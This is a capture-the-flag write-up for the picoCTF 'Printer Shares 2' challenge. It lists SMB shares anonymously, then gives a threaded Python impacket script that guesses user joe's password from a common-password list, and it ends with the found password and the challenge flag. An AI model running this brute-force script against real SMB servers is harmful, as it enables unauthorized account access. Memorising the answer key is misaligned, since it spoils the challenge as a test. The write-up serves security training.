# Printer Shares 2

## Overview

This is a **Hard General Skills** challenge from **picoCTF 2026**, made by *Janice He*.

The description says: "A Secure Printer is now in use. I'm confident no one can leak the message again... or can you?"

The server has two SMB shares: a public `shares` share and a private `secure-shares` share.

## Goal

Find a username and password clue in the public share, authenticate as that user, and read the flag from the private share.

## Tools Used

| Tool | What it does |
| --- | --- |
| `smbclient` | Lists shares and downloads files. |
| Python + `impacket` | SMB client used to read shares and test passwords. |
| A small password list (`10k-most-common.txt`) | Used for guessing the weak default password. |

## Important Concepts

- **Information disclosure:** a public text file can reveal valid usernames or password hints.
- **Default password:** printers and appliances often ship with weak/default passwords.
- **Authenticated share:** `secure-shares` denies anonymous access, but accepts valid user credentials.

## Step-by-Step Explanation

![The Printer Shares 2 challenge page](images/challenge-overview.png)

### 1. Inspect the public share

After launching the instance, check the port shown on the page (for example `xebec.cylabacademy.net:16217`).

List shares:

```bash
smbclient -L //xebec.cylabacademy.net -p 16217 -N
```

Connect anonymously to `shares` and download the files (`content.txt`, `kafka.txt`, `notification.txt`):

```bash
smbclient //xebec.cylabacademy.net/shares -p 16217 -N
```

Inside the SMB prompt:

```text
smb: \> ls
smb: \> get notification.txt
smb: \> exit
cat notification.txt
```

`notification.txt` says:

```text
Hi Joe,

We’ve identified a vulnerability in this printer. Until the issue is resolved, please use an alternative printer.

If you have never logged into the printer before, please note that the default password is currently in use.

Best,
The Operator Team
```

So the username is `joe`, and the password is a common default password.

### 2. Test common passwords against the private share

Using `impacket`, try each password from a common-password list:

```python
from impacket.smbconnection import SMBConnection
import concurrent.futures

HOST = 'xebec.cylabacademy.net'
PORT = 16217
words = [w.strip() for w in open('10k-most-common.txt', errors='ignore') if w.strip()]

def try_pw(pw):
    try:
        c = SMBConnection(HOST, HOST, sess_port=PORT, timeout=5)
        c.login('joe', pw)
        c.logoff()
        return pw
    except Exception:
        return None

with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
    for res in ex.map(try_pw, words):
        if res:
            print('FOUND', repr(res))
            break
```

The password found was:

```text
popcorn
```

### 3. Read the flag from `secure-shares`

```python
from impacket.smbconnection import SMBConnection
import io

c = SMBConnection('xebec.cylabacademy.net', 'xebec.cylabacademy.net', sess_port=16217, timeout=10)
c.login('joe', 'popcorn')

for f in c.listPath('secure-shares', '*'):
    name = f.get_longname()
    print(name, f.get_filesize())
    if name not in ('.', '..'):
        buf = io.BytesIO()
        c.getFile('secure-shares', name, buf.write)
        print(buf.getvalue())
c.logoff()
```

`secure-shares` contains `flag.txt`.

## Result

```text
academy{5mb_pr1nter_5h4re5_5ecure_3b099281}
```

## What We Learned

- Public shares can leak usernames and password hints.
- A private share is only as strong as its user passwords; default passwords are dangerous.
- `impacket` lets you enumerate SMB and test credentials from Python without needing `smbclient`.
